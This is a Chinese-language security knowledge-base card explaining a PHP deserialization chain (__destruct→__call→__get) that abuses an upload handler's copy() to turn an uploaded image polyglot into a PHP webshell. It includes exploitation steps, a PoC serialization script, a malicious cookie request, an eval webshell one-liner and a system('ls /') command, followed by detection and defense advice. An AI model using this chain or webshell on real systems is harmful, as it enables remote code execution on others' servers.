---
id: web-php-deserialization-call-get-method-map-upload-copy-image-webshell
title: PHP 反序列化 __destruct→__call→__get 方法名映射桥：调用上传处理的 copy 把图片马落地为 PHP
type: scenario
domain: web
path: web/php/deserialization
technique: php-deser-call-get-method-map-upload-copy-image-webshell
tags:
- php
- deserialization
- pop-chain
- magic-method
- call
- get
- file-write
- upload
- image-polyglot
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1191
  verified_at: '2026-12-13T21:43:01+08:00'
  notes: 已对照原文全文与全部17张截图核对：__destruct->__call->__get 映射、upload_img 的 copy 属性驱动写马、500 响应后落地执行均与源码及请求截图一致；应用代码漏洞，原文未标注框架受影响版本，未设 affected_versions
url: /docs/web/php/deserialization/web-php-deserialization-call-get-method-map-upload-copy-image-webshell/
draft: false
kb_aliases:
- __call 结合 __get 任意方法调用
- 魔术方法方法名映射桥
- cookie base64 反序列化
- 上传 copy 图片马改名
- filename_tmp 任意复制写马
---

## 一句话结论

当应用把不可信 Cookie 反序列化，且业务类里同时存在三种魔术方法——`__destruct()` 调 `$this->checker->index()`、`__call($name,$args)` 执行 `if($this->{$name}) { $this->{$this->{$name}}($args); }`、`__get($name)` 返回可控数组 `except[$name]`——攻击者就能让一个不存在的方法名经过 `__call → __get` 映射成任意真实方法并以空参数调用；把目标选为上传控制器的图片处理函数，其 `copy($this->filename_tmp, $this->filename)` 的源与目标都来自反序列化属性，事先上传的图片马（合法图片头 + PHP 代码）即被复制成 `xxx.php`，落地 webshell。

## 原理

- **反序列化入口**：登录校验逻辑从 Cookie 取出 base64 字符串后直接 `unserialize(base64_decode($cookie))` 并对结果做属性比较，攻击者完全控制反序列化出的对象图。
- **起点 `__destruct`**：`Register::__destruct()` 在 `registed` 为假时执行 `$this->checker->index()`。`checker` 是 public 属性，反序列化可把它指向另一个对象；`index` 在目标类上不存在，于是触发 `__call('index', [])`。
- **中转 `__call` + `__get`**：`__call` 的条件 `if($this->{$name})` 是**取值**而不是 `isset`，读取未声明属性 `index` 时触发 `__get('index')`；`__get` 返回 `$this->except['index']`——`except` 是可控映射表，填 `'upload_img'` 后返回字符串 `upload_img`；随后 `$this->{$this->{$name}}($arguments)` 变成 `$this->upload_img([])`，调用真实存在的方法。方法名由映射表决定、参数固定为原调用的参数数组，攻击者由此获得“在目标对象上调用任意已有方法”的能力。
- **落点 `copy` 写原语**：上传控制器的方法本质是：`filename_tmp`/`filename`/`ext` 都从对象属性取值；`ext` 非空且 `getimagesize($this->filename_tmp)` 通过时，执行 `@copy($this->filename_tmp, $this->filename)`、`unlink` 源文件并更新用户图片字段。反序列化时把 `filename_tmp` 设为已上传图片马在服务器上的绝对路径、`filename` 设为目标 `.php` 绝对路径、`ext=1`、`checker=0`（跳过其内部登录校验），`copy` 即把图片马内容原样写到 `.php` 路径。
- **为什么能过图片校验**：`getimagesize` 只按文件头魔数与结构判断类型，GIF89a/PNG 头加注释段内嵌 `<?php ... ?>` 的 polyglot 文件即可通过；Web 服务器按扩展名交给 PHP 解析，文件头字节之前输出的乱码不影响 `<?php` 段执行。
- **为什么上传改不了后缀还要绕**：正常上传流程把文件名固定改写为 `md5(原名).png`，攻击者无法直接得到 `.php` 后缀；反序列化链绕过了上传入口本身，借业务方法里“把 tmp 复制到目标路径”的既有逻辑完成改名，权限仍是 Web 进程，不需要额外漏洞。
- **触发时机**：`unserialize` 返回后对象图在请求结束时统一析构，`__destruct` 必然执行，因此请求任意会走到该登录校验的页面即可触发，不必访问上传路由；即使页面随后因属性比较失败返回 500，`copy` 也已在前一步完成。

## 触发条件

- 存在不可信 `unserialize` 入口（本例为 base64 编码 Cookie；同类入口还有参数、session、缓存）。
- 类集合中存在可串联的魔术方法组合：一个 `__destruct` 以固定方法名调用另一对象的未定义方法；该对象 `__call` 用变量方法名转发；`__get` 从可控数组返回方法名。
- 链尾存在“行为由对象属性驱动”的无参（或参数可空）方法，如上传处理的 `copy/rename`、数据库更新、文件删除。
- 上传功能接受含合法图片头的文件，且上传目录与复制目标目录 Web 可访问、`.php` 会被解析。
- 攻击者能得知图片马上传后的服务器路径（响应中的图片地址、md5 目录 + `md5(原文件名).png` 可推算）。

## 利用步骤

1. 正常走上传功能上传图片马（如 `GIF89a` 头 + 注释里的 `<?php @eval($_POST['t']);?>`），从返回的图片地址确认落盘路径 `A`（形如 `public/upload/<md5目录>/<md5(原文件名)>.png`）。
2. 审计源码确认类名/属性名与魔术方法转发逻辑：`__destruct` 里调用的是哪个方法名、`__call` 的条件写法、`__get` 的映射数组名、上传方法使用哪些属性做 `copy` 源和目标。
3. 构造对象图并序列化：外层对象 `registed=0`、`checker` 指向上传控制器对象；内层对象 `checker=0`（跳过登录校验）、`ext=1`、`except={'index':'upload_img'}`、`filename_tmp=A`、`filename=B`（目标 `.php` 绝对路径），其余属性按代码需要补齐。
4. `base64_encode(serialize(...))` 后放入 Cookie（本例 Cookie 名 `user`），请求任意触发登录校验反序列化的页面。
5. 请求结束时析构触发链路，`copy` 生成 `B`；访问 `B`，用 `t=system('ls /');` 之类验证执行，随后换成 eval 型一句话维持连接。

## PoC

```php
<?php
class Register {          // 提供 __destruct 入口
    public $registed = 0;
    public $checker;      // 指向上传控制器对象
}
class Profile {           // 上传控制器：__call/__get 转发 + copy 写原语
    public $checker = 0;  // 置 0，跳过内部登录校验
    public $ext = 1;      // 通过 if($this->ext)
    public $except = ['index' => 'upload_img'];   // __get 映射到真实方法
    public $filename_tmp = '/var/www/html/public/upload/<dir>/<md5>.png'; // 已上传图片马
    public $filename     = '/var/www/html/public/upload/<dir>/xxx.php';   // 目标
    public $upload_menu; public $img;
}
$p = new Profile;
$r = new Register;
$r->checker = $p;
echo base64_encode(serialize($r));   // 放入 Cookie: user=<输出>
```

```http
GET /index.php/home HTTP/1.1
Host: target
Cookie: user=<base64(serialize(Register{checker:Profile{...}}))>
```

```text
服务端：unserialize(base64_decode(cookie)) -> 请求结束 __destruct
  -> Profile::__call('index') -> Profile::__get('index')='upload_img'
  -> Profile::upload_img(Array()) -> copy(图片马, xxx.php)
访问：GET /upload/<dir>/xxx.php   POST t=system('ls /');
```

## 变体与关联

- **换链尾方法**：映射表指向目标类上任何“属性驱动型”方法即可复用本桥：删除任意文件（目标路径来自属性）、写入数据库字段、发起 HTTP 请求等；不限于上传处理。
- **换写原语**：`copy` 可替换为 `rename`、`move_uploaded_file`、`file_put_contents`，共同点是源可读、目标路径完全由对象属性控制；源文件不一定是图片，若目标方法无图片校验则任意文件均可复制。
- **图片马变体**：GIF89a/PNG/JPG 头 polyglot 均可；`getimagesize` 只看文件头，图片二次渲染/重编码才能破坏内嵌代码。
- **同类魔术链**：[[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]（四类魔术方法到 `call_user_func`）、[[web-php-deserialization-magic-chain-strsplit-debuginfo-call-file-write]]（魔术链写马）、[[web-php-deserialization-f3-cli-agent-destruct-mapper-call-system-rce]]（destruct→__call 映射到 system），本卡区别在于 `__call` 依赖 `__get` 二次跳转取真实方法名，且链尾是应用自身的上传 copy 业务方法。
- **框架无关性**：应用基于 ThinkPHP 5.1 只提供路由与自动加载，漏洞本体是应用代码的 Cookie 反序列化与上传处理，升级框架版本不能修复。

## 检测与防御

- **检测**：审计 `unserialize` 的输入是否来自 Cookie/参数；Cookie 出现 base64 长串且解码后为 PHP 序列化对象；类中存在 `$this->{$this->{$name}}(...)` 形式的变量方法转发与数组映射 `__get`；上传目录出现 `.php` 文件；同一会话先上传图片、随后图片文件被删除且同目录新增 PHP 文件（`copy`+`unlink` 时序特征）；页面出现 500 但目标 PHP 文件已生成。
- **防御**：不可信输入一律不做 `unserialize`（改用 JSON 或带 HMAC 签名/加密的 Cookie，并配合 `allowed_classes` 白名单）；上传文件服务端重命名为随机串且扩展名固定，存储目录禁止脚本执行；复制/移动上传临时文件时目标路径与文件名由服务端常量拼接，不取自可反序列化的对象属性；对图片做二次渲染去除内嵌代码。
